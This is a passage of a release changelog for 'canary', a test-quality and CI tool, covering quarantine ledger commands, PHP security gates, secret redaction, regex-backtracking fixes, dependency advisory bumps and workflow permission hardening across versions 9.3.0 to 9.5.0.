  (#1457).** `trial` prints its plan and writes nothing without `--yes`. With
  it, the candidates' markers are lifted in a throwaway worktree and a draft PR
  opens, leaving your checkout alone. `verdict --pr N` reads per-test results
  from a Playwright JSON or JUnit report and abstains when it has none; it never
  falls back to the run's overall conclusion. `--apply` keeps a passing test
  released and drops its rows, restores a failing, flaky or missing test's
  marker, and tells the blocking ticket about a failure. See `### Security` for
  the limits of `--apply`.
- **`canary-unquarantine quarantine` and `migrate`, the producer side (#1459).**
  `quarantine` writes a marker and a caused ledger row together, or neither, and
  refuses an unknown cause, a missing or already-skipped test, a corrupt ledger,
  or a `product-defect`, `blocked-data` or `pending-feature` cause with no
  `--issue`. `migrate` turns tag-style quarantine and bare skips into ledger
  rows, offline, keeping every ticket reference in the comment above the marker.
  It only shows the rows without `--yes`.

### Security

- **`canary-unquarantine verdict --apply` checks the trial manifest against the
  default branch (#1496).** It tells only a ticket the row names there, lists a
  hand-off leaf for a person with no comment or re-point, and refuses a blocker
  or ledger row that doesn't match, or a cross-repository head. It also refuses
  a partial clone and a manifest path with a segment spelled `.git`, and runs
  git with hooks off, so the settle commit is unsigned and skips your own hooks.
  **This narrows code execution on your machine and does not end it.** A symlink
  on a trial branch can still run code during `--apply`, so only run it on a
  trial you trust; #1562 tracks refusing such a path and #1560 tracks never
  checking out the trial tree. In this release `--apply` can also corrupt a
  non-UTF-8 test file it restores from the trial's base commit (#1573; fixed
  since by #1605, under Unreleased: the settle now refuses such a file), and
  some manifest fields are still unchecked (#1549).

- **`@hono/node-server` bumped to 2.1.6 (GHSA-rmxm-3fg6-px4f).** The transitive
  dependency (via `@modelcontextprotocol/sdk`) moves in both the `ts/` and
  `npm/` lockfiles. Exposure was low: the affected `serveStatic` helper appears
  nowhere in `ts/src` or `npm/src`, and the MCP server is stdio only. This
  clears the audit finding; it does not close a reachable path.
- **`body-parser` bumped to 2.4.0 (GHSA-27r3-jxmh-p828) and `fast-uri` to 3.1.9
  (GHSA-w74x-v6f9-j3xg, GHSA-333x-w4r6-6crp, GHSA-wjr9-j795-jxcr,
  GHSA-xhq7-xmqj-769h).** Both transitive dependencies move in the `ts/` and
  `npm/` lockfiles. No canary code changes.
- **`ip-address` bumped to 10.7.4 (GHSA-rxp7-6hxx-x8q5).** The transitive
  dependency (via `@modelcontextprotocol/sdk` → `express-rate-limit`) matched an
  `Address6` zone identifier in quadratic time before its length limit, so a
  single long string could stall the process. Both the `ts/` and `npm/`
  lockfiles now resolve the patched version.
- **JUnit root detection no longer backtracks exponentially (#1538, CWE-1333).**
  `canary history record` and `canary testtracker` could stall on a crafted
  report whose prolog never reaches a root element. Each prolog item now ends at
  its first terminator, so the scan is linear. A document that was recognised
  only because a comment or processing instruction stretched past its own end,
  such as one whose real root is not JUnit, is now refused. So is a valid prolog
  with a declaration, a doctype with an internal subset and a processing
  instruction before the root, which only ever passed by accident. A prolog of
  about 1.67 million items now overflows the regex stack, down from about 2.39
  million; the command exits 1 and records nothing.

### Changed

- **`canary ticket-update` no longer exits 0 for an action that failed or could
  not run (#1413).** It exits 1 when a comment was not posted, the current
  status could not be fetched, `--dry-run` finds an unreachable target, or only
  one of the two actions has Jira credentials, and 3 (abstained) when no action
  could run for lack of them, which means Jira was contacted zero times; scripts
  relying on exit 0 will see this. `--help` no longer promises `--result` and
  `--test-file` defaults that never existed.
- **`canary testtracker push` refuses a payload that would lose its catalog
  under CI (#1355).** Fitting a run over the 4 MB ingest budget drops
  `collected`, so the suite lands unmeasured; the push used to warn and exit 0.
  With the new `--strict-budget` (on by default when `CI` is set) it exits 1
  before sending anything when the fit would drop the catalog or stay over
  budget, naming the measured size and the budget. `--no-strict-budget` restores
  the warn-and-push behaviour under CI; outside CI it remains the default.
- **The `### Mutation` section discloses survivors with no test attribution**
  (#1404, ADR 0037). A survivor without `coveredBy` now reads "attribution not
  recorded" instead of "no covering test", which claimed a coverage gap nobody
  measured, and a line under the headline counts such survivors and points at
  `coverageAnalysis: perTest`. This completes the counting rule that shipped in
  v9.4.0 (#1302). Consumers upgrading across v9.4.0 should expect those
  survivors to stay `survived`, so `noCoverage` drops, `survived` can rise, and
  a run that used to exit 0 can now exit 1. The disclosure itself changes report
  text only: no verdict, exit code or `mutation-report.json` field moves.
- **`canary-ci-ready`'s flakiness check reads the `canary-unquarantine` audit's
  classes (#1459)** instead of judging issue state by hand. Blocked counts as
  verified; candidate, stale and unledgered are flagged; unlinked fails; and
  abstained is unknown, never clean.

### Fixed

- **The security ledger no longer prints a false `Supply chain: 0` (#1436).**
  `docs/SECURITY_LEDGER.md` showed 0 while `npm audit` found 6 across three
  lockfiles, because no audit ever ran and the renderer printed an empty default
  as a count. `harness-security.yml` now audits every tracked lockfile into
  `.harness/security/supply-chain.json`. The line reads a real count with its
  severities, lockfile count, audit date and commit, or `not measured` with the
  reason when no audit is recorded, no lockfile is tracked or any audit failed.
  Anyone reading the ledger should expect `not measured` until the first scan on
  `main` lands through `chore/security-ledger`, and then a number above 0. That
  jump is the first real measurement, not a new vulnerability. Totals are summed
  per lockfile, so one advisory in two lockfiles counts twice. Nothing gates on
  the count. The per-snapshot `Supply` table column is gone.

- **An append no longer makes a history store unreadable (#1297).**
  `NdjsonHistoryStore.pushRun` assumed the store ended in a newline, so on a
  file left unterminated by another tool or a hand edit the new record joined
  the last line, and every later read threw `HistoryContentError`. A separator
  now goes in when the file has content and no final newline. A store already
  corrupted by a joined line is still refused.

- **`canary history push --dry-run` abstains with no remote store (#1412).**
  With neither `--db-url` nor `CANARY_HISTORY_DB_URL` it printed
  `would push run` and exited 0, promising a push that can't happen. It now
  exits 3 with the same message as the real push. A dry run with a remote
  configured is unchanged.

- **guardian: a coverage report can no longer verify a file it never measured
  through two more paths (#1414, #1415).** `resolveFromReport` takes an optional
  repo root and anchors its keys when given one; two-argument callers behave as
  before. A relative key from a report in a root `coverage/` directory is now
  looked up across the repo. Found under more than one directory, the entry is
  dropped and every candidate falls to a lower tier, so it never returns
  `coverage-verified`. Found under exactly one, it binds to that path only.

- **guardian: lines above a file's first record are not scored as uncovered
  (#1408).** When the lexer lost its place, imports and signatures above the
  first recorded line were attributed to line 0, which has no hits, and reported
  as uncovered code. They now get no attribution and stay not-coverable.

- **`common_imports` counts every consecutive Python import line (#1311).**
  `PatternMatcher` let one bare `import` match run on through the following
  `import` and `from` lines and kept only the first module, so later modules
  were dropped from the conventions used for generated tests. Order can change
  as a result, because modules sort by their real counts.

- **`migrate --framework` rejects an unknown name (#1416)** with exit 1 and the
  known list, before any write, instead of silently using detection.

- **`canary ci-ready` windows flakiness per suite, by timestamp (#1506).**

- **`canary php audit` fails on abandoned-only lockfiles (#1469).** Composer
  2.10 sets exit bit 1 for abandoned packages too, which the parser read as
  drifted advisories and abstained; each abandoned package is now a finding.

- **The session siren checks the installed plugin, not the marketplace clone
  (#1491).** Check 4 read the plugin version from the marketplace clone, so
  after `claude plugin marketplace update` it went quiet while the plugin Claude
  Code loads was still behind. That was a false green. It now compares the CLI
  with the version in `installed_plugins.json`. A new check 4b reports an
  install whose `gitCommitSha` differs from the marketplace HEAD, which catches
  the stale-files-same-version case that a version string can't. If the
  installed record can't be read, it reports cannot-verify instead of staying
  silent. The session siren now has its first execution tests, in
  `ts/test/install-siren.test.ts`.

- **Session siren check 4b compares against origin, not an unfetched HEAD
  (#1495).** It now uses the clone's `origin/<branch>` and abstains loudly when
  the clone's last fetch is over a day old or missing, instead of passing.
  _Superseded by #1604, under Unreleased: check 4b now compares against origin's
  live HEAD from `git ls-remote`, and the fetch-age abstention is gone._

- **Named-secret redaction no longer garbles its own placeholders (#1400).**
  `buildPayload` redacts every failure field twice, and the second pass replaced
  a named value again wherever it appeared inside a placeholder: `TOK='secret'`
  became `<<secret:TOK>:TOK>`, and a value equal to another variable's name
  rewrote that name's placeholder even on one pass. Named secrets are now
  replaced in a single pass that leaves a value alone only when it lies wholly
  inside an existing `<secret:NAME>` placeholder. A value that overlaps a
  placeholder and runs past it is still redacted, so the placeholder is broken
  rather than any part of the value kept. No value leaked; only the text was
  mangled.

- **Every workflow's Node comes from `.nvmrc` (#1428).** Seven `setup-node`
  steps in `batwoman.yml`, `docs-lint.yml`, `harness-architecture.yml`,
  `harness-quality.yml` and `leak-gate.yml` still hard-coded
  `node-version: '20'`, below the harness CLI's engine floor (the `EBADENGINE`
  mismatch behind the #1401 flake). They now read `node-version-file: .nvmrc`.
  `ts/test/workflow-hygiene.test.ts` fails on any literal `node-version:`; only
  a `matrix.*` or `steps.*.outputs.*` expression is allowed, for jobs that
  deliberately run another runtime.

- **Close releases no longer cancel each other's `latest` advance, and two
  racing advances cannot both move it (#1481).** `release.yml`'s
  `advance-latest` job shared one `latest-tag` concurrency group, and GitHub
  keeps one pending run per group, so a third release close behind a second
  could cancel the second's pending advance. The group is now keyed per tag
  (`latest-tag-<tag>`). Without the shared queue, two runs could both pass the
  highest-stable-tag guard, so the tag push is now a compare-and-swap:
  `--force-with-lease=refs/tags/latest:<sha>`, leased on the `latest` SHA read
  from origin before the tags are fetched and ranked. A rejected push re-runs
  the guard once against the fresh state, which turns an older release into a
  no-op. A second rejection fails the step loudly, and re-running it is safe.
  `ts/test/release-advance-latest.test.ts` asserts the per-tag group, the lease
  read ahead of the guard and the absence of a bare `--force`, and runs the step
  against a local bare remote with a second run moving `latest` mid-step. CI can
  only exercise this statically and against local remotes; the next real release
  is its first live run.

- **Overlapping workflow runs no longer overwrite a force-pushed ref, and
  `latest` never moves backwards (#1427).** `release.yml`'s `advance-latest` job
  force-pushes the `latest` tag, and its runs queue in the order their publish
  finishes, not tag order, so an older release that finished later moved
  `latest` back to itself. The step now advances only when the release is the
  highest stable `vX.Y.Z` tag on origin (`scripts/highest-stable-tag.mjs`, which
  ranks numerically and ignores pre-releases); otherwise it logs a notice and
  leaves `latest` alone. The job keeps a non-cancelling concurrency group (keyed
  per tag since #1481, above). `ts/test/workflow-hygiene.test.ts` now fails on
  any force push outside a non-cancelling concurrency group, and on a group on
  the required `security` job. `ts/test/release-advance-latest.test.ts` runs the
  step against a local bare remote.

- **`overlay list` no longer reports a bare `up to date` from a stale cache
  (#1324).** The freshness check never asks the remote, so a zero "behind" count
  only means the clone matched its remote at the last fetch. The status now says
  `up to date as of <last fetch time>` (from `.git/FETCH_HEAD`, or the clone's
  own reflog entry when it was never re-fetched) and `unknown (never fetched)`
  when nothing records a fetch. `canary doctor`'s overlay freshness label
  carries the same wording.

- **`analyze_file` existing-test paths (#1371).** A root-level test file whose
  name starts with `..` (for example `..foo.test.ts`) is now listed in
  `existing_tests` as a project-relative path instead of an absolute one. Only a
  leading `..` path segment counts as leaving the project root now.

- **guardian: a transient GitHub error no longer fails the check (#1467).** The
  sticky-comment client now retries a 5xx, a 429, or a rate-limited 403 up to 3
  attempts in total, waiting 1s then 2s or the `retry-after` the response names
  (capped at 60s). This covers the comment lookup and the update. The
  comment-create POST is retried only on a 429 or a rate-limited 403, which
  GitHub rejects before processing; a 5xx there is not retried, because GitHub
  may already have created the comment and a re-POST would stack a second
  sticky. A post that still fails degrades to a `::warning::` naming the HTTP
  status. The rendered verdict then goes to the job log and the step summary,
  and `pr-check --post-comment` exits with the computed verdict's code. Before
  this, a single `GitHub API 500` from the comment POST replaced that code with
  exit 1 on the required `guardian` check. Any other 4xx (404, 422) is still not
  retried and still fails loudly. A 403 or rate-limit degrade now also prints
  the verdict to the log and summary. `canary briefing --comment` no longer
  reports a GitHub 5xx as a missing write permission.

- **guardian: a network failure while posting no longer fails the check
  (#1478).** Node's `fetch` rejects on a reset socket, a DNS failure, or a
  connect timeout instead of returning a status, so the #1467 retry never saw
  it. The comment lookup and update now retry those errors with the same 1s/2s
  backoff. The comment-create POST is never re-sent after one, because the
  request may already have landed. A failure that outlives the retries degrades
  like a 5xx: a `::warning::` naming the error code, the verdict in the log and
  the step summary, and the computed verdict's exit code. Any other thrown error
  still fails loudly.

## [9.5.0] - 2026-10-23

### Added

- **PHP support (#1465).** `phpunit` and `pest` join the framework registry and
  run through the project's own `vendor/bin`. `phpunit.xml(.dist)` and
  `composer.json` (`phpunit/phpunit`, `pestphp/pest`) are detected, and a
  `phpunit.xml` next to `tests/Pest.php` is read as Pest, nested packages
  included. `canary init phpunit` scaffolds `phpunit.xml.dist` and `tests/`.
  `phpunit` is `supported`, not `preferred`, so language-blind `api`
  recommendations for Python and JS projects are unchanged. `pest` is not a
  classifier hint, because the English word would steal prompts.
- **`canary php floor`, a gate.** It fails a PHP runtime below its branch's
  PHP2Shell patched floor (CVE-2026-109618, CVE-2026-109619: 8.2.35, 8.3.36,
  8.4.27, 8.5.12). 7.4 through 8.1 have no upstream fix, so an upstream build
  there fails. A distro build below the floor (`8.3.6-1ubuntu…`) and a
  pre-release of the floor version itself (`8.3.36RC1`) are skipped, not judged,
  because the number cannot prove either way; a distro build at or above the
  floor passes. A run where nothing could be judged exits 3, and `--strict`
  exits 3 on any skip. It takes `--php-version` for hosts it cannot reach, and
  reports the `session.upload_progress.enabled` stopgap when it probes a binary.
- **`canary php audit`, a gate.** It runs `composer audit --locked` and fails on
  advisories or abandoned packages. Its denominator is the `composer.lock`
  package count, so a missing, empty, unreadable or unparseable lockfile, or a
  composer that cannot run, exits 3 instead of reading as clean. So does a
  composer exit code that claims findings the parser did not find.

### Changed

- **CI tracks harness 13 (`@harness-engineering/cli@13`) (#1420).** All six
  workflow pins move from `@12`. harness 13 makes the arch ratchet measure
  `circular-deps`, `layer-violations` and `forbidden-imports` for the first time
  (Intense-Visions/harness-engineering#2235), and it found two `import type`
  cycles in `npm/src` that no gate had reported. Both are broken by moving the
  shared types into leaf modules (`npm/src/doctor-types.ts`,
  `npm/src/reporters/ingest/types.ts`), with the original modules re-exporting
  them, so the published types are unchanged. `scripts/arch-verdict.mjs` now
  prints its `NOT MEASURED` caveat from the report's `measurements` block rather
  than for all three metrics unconditionally. The entropy, perf and docs
  ratchets are re-stamped to 13.0.0; their counts were identical on 12.10.1 and
  13.0.0.
- **Bin verification is its own release job and gates only the `latest` advance
  (#1439, ADR 0042).** `release.yml` moves "Verify the published manifest ships
  every bin" out of `publish` into a `verify-bins` job (`needs: publish`). The
  GitHub Release now depends only on the npm publish it announces, so a slow
  registry no longer strands a good release without one. `advance-latest` needs
  `[publish, verify-bins]`, so the git `latest` tag still never moves over a
  failed (exit 1) or abstained (exit 3) check. The verdict, including "NOT
  verified" on an abstention, is written to the job's step summary, and
  `verify-bins` checks the exact name@version `publish` reports as job outputs.
  Permissions are now per job: the workflow default is `contents: read`, only
  `publish` holds the OIDC token, and `verify-bins` is read-only. Recovery after
  an abstention is a re-run of `verify-bins`, then `advance-latest`.

### Fixed

- **Registry code no longer runs under a write token in `harness-security.yml`
  or `arch-snapshot.yml` (#1426).** Both workflows granted `contents: write` to
  every job. Their scans ran a floating `@harness-engineering/cli` through `npx`
  while `actions/checkout` held that token in `.git/config` (CWE-250, CWE-272).
  Only the final standing-branch push needs write. Each workflow is now
  `contents: read` at the top. The scan job uploads what it refreshed, and a
  separate push job (`ledger`, `push`) with `contents: write` and no `npx`
  downloads it under `runner.temp`, copies only the named files and pushes. The
  required `security` check keeps its name, and the new `ledger` job is listed
  as advisory. `ts/test/workflow-hygiene.test.ts` now fails on a top-level
  `contents: write` outside an allowlist with stated reasons, and on `npx` in a
  write job of either workflow.

- **The pre-commit hook no longer drags the security ledger into unrelated
  commits (#1446).** It regenerated and staged `.harness/security/timeline.json`
  and `docs/SECURITY_LEDGER.md` whenever any other file was staged, which also
  swept in any snapshot a local `harness check-security` run had left in the
  timeline. It also skipped the one case that needs a refresh, a commit staging
  the timeline alone. The step now runs only when the timeline, the ledger, or
  `scripts/security_ledger.mjs` is staged, and a failed refresh says so instead
  of passing silently. CI stays the canonical writer. Guarded by
  `ts/test/precommit-ledger-scope.test.ts`.

- **`harness check-deps` reads `npm/src`, and test fixtures no longer move the
  arch and entropy ratchets (#1443).** No layer pattern matched `npm/src`, so
  `check-deps` analysed 468 modules and passed with a cycle planted there. Two
  layers now cover it, `npm-cli` over the published `npm-reporter` leaf, and the
  count is 501. Separately, `**/test/fixtures/**` (dot-directories included) is
  excluded from both analyzers, so a deliberately broken fixture no longer
  counts against the ratchets; the entropy count falls 140 to 114, all 26 of
  them fixture files. The two fixture entry points that only existed to keep
  fixtures from reading as dead are removed from both `entryPoints` lists.
  `ts/test/analysis-scope-rehearsal.test.ts` plants both cases against the real
  CLI on a throwaway project.

- **The required `security` check runs on the pinned Node and one resolved CLI,
  and a red `harness validate` explains itself (#1401).** `harness-security.yml`
  ran Node 20, below a CLI dependency's `node >=22.19.0`, and re-resolved the
  floating harness major in every step. It now uses `.nvmrc` and the #1248
  `HARNESS_CLI_EXACT` pin, runs `harness validate --json`, and on failure logs
  the exit code and the result (or says the result was empty) and uploads it as
  an artifact. The original no-output failure was never reproduced. This change
  removes the nondeterministic inputs and adds diagnostics. It does not prove a
  root cause.

- **The ingest reporter's JWT redaction rule is linear-time (#1400, CWE-1333).**
  The old `\beyJ…` regex retried from every `eyJ` in a run of token characters,
  so a test failure echoing `eyJ-eyJ-…` stalled the run before truncation (256
  KB took ~13 s). The rule now scans each dot-separated run once (256 KB: ~1 ms)
  and redacts exactly what the old regex did, pinned by a differential test
  against it.

- **The engine's lockfile moves hono to 4.13.13 (#1431)**
  ([GHSA-5r4p-p66f-jhc7](https://github.com/advisories/GHSA-5r4p-p66f-jhc7)).
  `ts/package-lock.json` resolved hono 4.13.7, pulled in by
  `@modelcontextprotocol/sdk`, and hono 4.12.4 to 4.13.10 has a `serveStatic`
  double-decode that can bypass middleware on static paths. Canary never imports
  hono or `serveStatic`, and its MCP server runs over stdio, so nothing was
  reachable. The bump only clears the audit finding. It changes the lockfile and
  nothing else: no manifest edit, no other package moves.

- **`scripts/harness-report-summary.mjs --arch` abstains when the CI report has
  no `arch` entry (#1369).** It exited 0, so a skipped or unrun arch check read
  as green to a caller that had asked for the arch verdict. It now exits 3 with
  an `::error title=harness arch::` annotation saying the result is missing. A
  new violation in the supplied `--arch` detail report still exits 1, which
  outranks the abstention; before this, that case also exited 0. Without
  `--arch`, a missing entry still exits 0.

### Removed

- `ts/test/harness-complexity-eof.test.ts`, the #587 characterization pin. The
  upstream `functionLength`-to-EOF defect no longer reproduces on 12.10.1 or
  13.0.0 (string-brace, comment-brace and one-line-arrow shapes, each beside a
  live 62-line positive control).

## [9.4.0] - 2026-10-19

### Security

- **TestTracker no longer receives credentials echoed in failure text (#1354).**
  The Playwright ingest reporter and `canary testtracker push` redact emails
  (`<email>`), JWTs (`<token>`), bare 32+-character credentials containing both
  a digit and a letter (`<token>`) and the values of the env vars named in
  `CANARY_INGEST_REDACT_ENV` (`<secret:NAME>`). The redaction applies to error
  messages, stacks and skip reasons, before truncation, so a cut never leaves a
  fragment. Test titles get only the email, JWT and named-secret rules, so
  `full_title` keeps its shape. Titles that redact to the same text are sent as
  one row. Redaction is **on by default**, and `CANARY_INGEST_REDACT=0` turns it
  off. A 40-hex SHA in failure text now reads `<token>`.

### Fixed

- **`canary history push` with no db-url now abstains instead of reporting
  success (#1296).** With neither `--db-url` nor `CANARY_HISTORY_DB_URL` set,
  the store fell back to a local NDJSON store at the very file being pushed,
  whose run_id dedup made the push a guaranteed no-op, yet the command printed
  `Pushed run ...` and exited 0. It now prints
  `Abstained ... Nothing was pushed: no remote store is configured` and exits
  **3** (the CLI-wide abstention code). `--dry-run` is unchanged. Scripts that
  ran `history push` without a remote and relied on exit 0 will now see exit 3.
  The empty-store notices from `history flaky|timeline|summary` and `analyze`
  now say `canary history record` instead of pointing at `push`.
- **`canary history record` no longer stores a vitest run with a file that
  failed to load as `failed: 0`.** A vitest file that fails outside any test (a
  missing import, a syntax error, a throwing file-level hook) is written with
  `status: "failed"` and the error in the file's `message`, and has no assertion
  to carry it, so the recorder dropped it. Each such file is now one failed row
  named `<file> (file failed outside any test)`, with the file as `test_file`
  and vitest's `message` as `error_text`. A file whose only failures are its
  tests is not counted twice. A report where every file fails to load still
  abstains as empty
  ([#1351](https://github.com/bop-clocktower/canary/issues/1351)).
- **One red gate in `validate` no longer skips the gates after it.** The docs,
  entropy and perf scan steps and the security-ledger check had no `if:`, so
  they ran only on success: a failed entropy ratchet skipped both perf scans,
  and the perf ratchet then abstained on a merge-base baseline nobody wrote,
  turning one real finding into two red gates and leaving the perf delta
  unmeasured. Every step after the CLI resolves now runs `if: !cancelled()`; the
  ones that use the CLI also require it to have resolved, so a setup failure
  stays one red step instead of an abstention per ratchet.
  `workflow-false-green.test.ts` fails on a step that drops either guard.
- **Guardian no longer calls an edit inside a multi-line expression
  "non-executable".** lcov records a multi-line statement on one line, so a
  changed ternary arm, a term of a multi-line `a +` initializer, a method-chain
  link or a property of a multi-line object literal had no record of its own and
  was headlined `✅ nothing to test: only non-executable lines changed`, a false
  green on a required check. The report tier now reads the changed file's source
  and scores such a line by its statement's recorded line, so it gets a coverage
  verdict or a finding. Comments, blank lines and statements the instrumenter
  recorded nowhere (types, signatures, imports) stay non-executable. A source
  that cannot be judged (unreadable, over 2 MB, shorter than the diff, or with
  unbalanced brackets) now fails closed and is scored, where before it read as
  `nothing to test`
  ([#1314](https://github.com/bop-clocktower/canary/issues/1314)).
- **`migrate --check` honors `--framework` (#1353).** The freshness gate dropped
  the flag, so a repo migrated with a scaffold-less framework (locust, stryker,
  pact, axe-core, backstopjs) was checked against the empty detected shape set:
  zero skills examined, exit 3, about skills that were deployed and current.
  `--check` now resolves its shape set the way `--apply` did. The
  `--adoption-report` `skills` piece still checks detected shapes only, and its
  zero-match detail now says so and points at
  `canary migrate --check --framework <name>`.
- **Piped `canary` output is no longer cut off at the pipe buffer** (#1382;
  #1284, #1356). Three forced-exit paths called `process.exit` while stdout
  still had queued writes, so `canary … | jq` lost everything past 64 KiB on
  macOS (about 143 KiB on Linux). Every forced exit now drains stdout and stderr
  first.
- **Guardian coverage matching no longer binds a file to the wrong report
  entry.**
  - A report written under one package (`pkg-a/` → `src/index.ts`) no longer
    supplies hit counts for a same-named file in a sibling package or at the
    root. Report keys are anchored to where the report is rooted before matching
    (#1406; #1291).
  - coverage-json keys written on Windows (`src\\x.ts`) are normalized to `/`,
    as the lcov and Cobertura readers already did (#1340).
  - Cobertura `filename` attributes have their XML references decoded, so
    `src/a&amp;b.py` matches `src/a&b.py` (#1342).
  - A `<class` inside a Cobertura CDATA section or processing instruction is no
    longer read as a real tag, which let a crafted `coverage.xml` credit one
    class's hits to a fake filename (#1391; #1360).

  Each of these used to drop the unit silently to the graph/heuristic tier and
  blame a stale report or scope gap.

- **Guardian no longer proves a module type-only when a line holds runtime code
  after a type.** `export type A = string; register('x');` and an interface
  closed by `} register('y');` were read as type-only, suppressing a real "never
  executed" finding (#1343).
- **`guardian mutation --report` no longer reports all-killed for survivors
  without `coveredBy`** (#1302). Stryker only writes `coveredBy` under
  `coverageAnalysis: perTest`, so under `all` or `off` every survivor was
  demoted to `no-coverage` and the run exited 0. Only an explicit empty
  `coveredBy` demotes a survivor now; such runs will report their survivors.
- **Guardian hard-gate and GitHub error handling.**
  - Hard-gate context verification reads every page of check runs. A real
    context past the first 30 was refused as a phantom, which pushed operators
    toward `--force` (#1334).
  - Branch names are percent-encoded in hard-gate REST paths, so `release#2` is
    no longer cut off at the `#` (#1335).
  - `pr-check --gate <value>` outside `soft`/`hard` prints a `WARNING:` and uses
    the configured gate, matching the config rule, instead of silently running
    soft (#1336).
  - `precision --days` and `watch --interval` reject values their consumers
    cannot hold: a huge `--days` crashed with `RangeError`, and an `--interval`
    past setTimeout's ceiling polled every millisecond (#1337).
  - A non-JSON GraphQL error (a 502 HTML page) reports
    `GitHub GraphQL <status>: …` instead of a `SyntaxError` (#1338).
  - A rate-limited 403 is reported as a rate limit, not as a token missing write
    permission (#1339).
- **`canary migrate` skill deployment.**
  - A skill copy that fails part-way no longer leaves a partial tree that reads
    as "local edits — not overwritten" on every later run. Copies are staged and
    swapped in only when complete (#1348).
  - A `~/.canary/skills` skill no longer overwrites an overlay skill that uses
    the same directory name with a different skill name. The first tier to claim
    a directory wins, as it already did for names (#1349).
- **Python test linting.**
  - `//` (floor division) before a `"""` opener is no longer read as a comment,
    which hid the string and misread the code after it (#1344).
  - A test body now ends at a dedented `def` or `class`, so a class method
    followed by a top-level test no longer runs into it (#1345).
- **The release workflow waits about 10 minutes for npm to show a publish**
  (#1393; #1331). The 60 s window abstained on v9.3.0's good publish and skipped
  the GitHub Release. It still exits 3 if the version never appears.

### Performance

- Guardian groups instrumented-tree paths in linear time; a 10k-entry report
  spent about 0.3 s per call, run up to three times per check (#1341).
- The vacuity scanner's declaration patterns run in linear time over
  string-blanked fixtures; a 4,000-line template-literal fixture took 1.4 s
  (#1346).

### Changed

- **The mutation report's `noCoverage` and `sampled` counts drop by the mutants
  that never ran a test** (#1306, ADR 0037). Stryker mutants with status
  `Ignored`, `CompileError`, `RuntimeError` or `Pending` (or a status Stryker
  adds later) were counted as `no-coverage` and inside `sampled`, so the
  `killed/sampled` headline had untested mutants in its denominator and a mutant
  that failed to compile read as a coverage gap. They now go in a new `untested`
  field on `mutation-report.json`, always present, zero included. `sampled` is
  now the mutants a test ran against, and `sampled + untested` is the Stryker
  report's mutant total. `noCoverage` and `sampled` from earlier runs are not
  comparable. The `### Mutation` section prints the untested count on every
  non-abstained report, zero included, and on every abstention where it is not
  zero, so another abstain reason never hides it. A run where no mutant ran a
  test abstains (exit 3) with a reason that names the count instead of saying
  "zero mutants".
- **`canary ticket-update` exits 1, not 0, when an attempted transition fails**
  ([#1283](https://github.com/bop-clocktower/canary/issues/1283)). The command
  printed `Transition failed` and still exited 0 unless the reason started with
  the warning glyph, so `transition API call failed` and an unreachable target
  status read as success to a CI step gating on `$?`. Exit 1 matches the
  command's other failed-action exits. `--dry-run` still exits 0, since a dry
  run never executes the transition.
- **`canary guardian pr-check` on a test-only diff whose added test asserts
  nothing exits 3, not 0** (#1305). No source unit was checked, so the run
  abstains, under both `--gate soft` and `--gate hard`. That matches the same
  diff with an asserting test, or with `weakTests: false`. Before, the advisory
  `weak-test` finding lifted the run past both abstain exits, so a worse test
  turned an abstention into a pass. The `weak-test` findings are kept. The JSON
  payload and the analysis record carry `abstained: true` (`checked: 0`). The
  comment and text headline read
  `abstained: no source unit checked (only added tests were judged)`. A CI step
  that read exit 0 on such a PR as a pass must treat 3 as "not checked".

### Added

- **katana `pending-feature` ledger cause.** The quarantine ledger has a fifth
  cause for a correct test whose feature has not shipped or is behind a flag
  that is off. Before this, producers filed those rows as `blocked-data`, so
  dashboards could not tell "waiting on the feature" from "waiting on test
  data". Like `product-defect` and `blocked-data`, it requires an `issue`:
  manhunter flags `out as pending-feature with no linked issue`. A new parity
  test fails if manhunter's copy of the issue-requiring causes drifts from
  katana's. No schema bump; existing rows are unchanged (#1330).

## [9.3.0] - 2026-10-12

### Added

- **`canary testtracker push --junit <file…> --suite <name>`.** vitest,
  `node --test`, Newman and Maestro can now report to TestTracker: the command
  reads their JUnit XML and sends it through the Playwright ingest reporter's
  own payload builder and push. It prints its denominator, sends `collected`,
  keeps same-named tests in different files apart, and abstains (exit 3) on a
  report with zero testcases instead of pushing an empty run. See
  [Ingest Reporter](docs/wiki/Ingest-Reporter.md#other-runners-junit-xml)
  (#1320).
- **`canary migrate` finds test configs below the root.** In a repo that
  declares no workspace, the config tier now also looks up to 3 directories
  down. It skips `node_modules`, `.git`, and build and tool output. A package
  whose only test evidence is, for example,
  `Mobile/android/android-app/wdio.conf.ts` now detects as wdio/mobile, and the
  evidence names that path. If nested configs declare different frameworks,
  detection abstains and lists them instead of picking one by walk order. A
  workspace root is never walked: its packages are probed one by one, as before
  (#1212).

### Fixed

- **canary-savant's pytest-integration tests no longer fail as if broken when
  `python3` has no pytest.** They used to report three assertion failures
  (`expected undefined to be 'passed'`) on a dev machine without pytest. A
  vitest `globalSetup` in `agents/skills` now probes `python3 -m pytest` once.
  Locally a missing pytest prints
  `pytest not installed — skipped 3 integration tests` and skips them. Under
  `CI` or `CANARY_REQUIRE_PYTEST=1` it fails the run, so the required "Skills
  (JS)" check cannot go green on an abstention. pytest is now declared in a root
  `requirements-dev.txt` (`mise run setup:python`), which both CI jobs that need
  it install from (#1239).

- **Workflow hygiene: least privilege, format gate, actionlint** (#1236, #1237,
  #1238).
  - `harness-architecture.yml` now declares `permissions: contents: read`.
    Before, it ran with the repository's default token scope.
  - `batwoman.yml` is prettier-clean. The `ts` `format:check` gate now covers
    `.github/workflows/*.yml`, so workflow YAML cannot drift out of format
    again.
  - actionlint 1.7.12 reports zero findings. The 3 `SC2016` hits are intentional
    single quotes around `node -e` JS. The 3 `SC2086` hits are the `*_BASE_FLAG`
    expansions, which must stay unquoted because each one expands to zero or
    four arguments. All 6 get scoped `shellcheck disable` directives with a
    reason, and a test keeps the flags unquoted.
  - A new advisory `actionlint` job (`workflow-lint.yml`) runs actionlint on
    every PR.

- **Gemini CLI commands match their skills again, and CI keeps them that way.**
  The generated `agents/commands/gemini-cli/harness/*.toml` files inline each
  skill's `SKILL.md`. They had not been regenerated since 2026-07-19, so Gemini
  users got months-old instructions, and six skills (judomaster, manhunter,
  mission-briefing, rewind, ship, shiva) had no Gemini command at all. All 12
  are now regenerated with `@harness-engineering/cli@12`. The six rewritten
  files changed only in their inlined `SKILL.md` text, not in the generator
  template. The new `scripts/gemini-commands-drift.mjs` regenerates into a temp
  dir and fails on any changed, missing or stale file. Its failure message gives
  the fix: `node scripts/gemini-commands-drift.mjs --write`. If the generator is
  unavailable or emits nothing, it abstains with exit 3 instead of passing. It
  runs as a blocking step in the Quality & Integrity `validate` job (#1249;
  #1270).

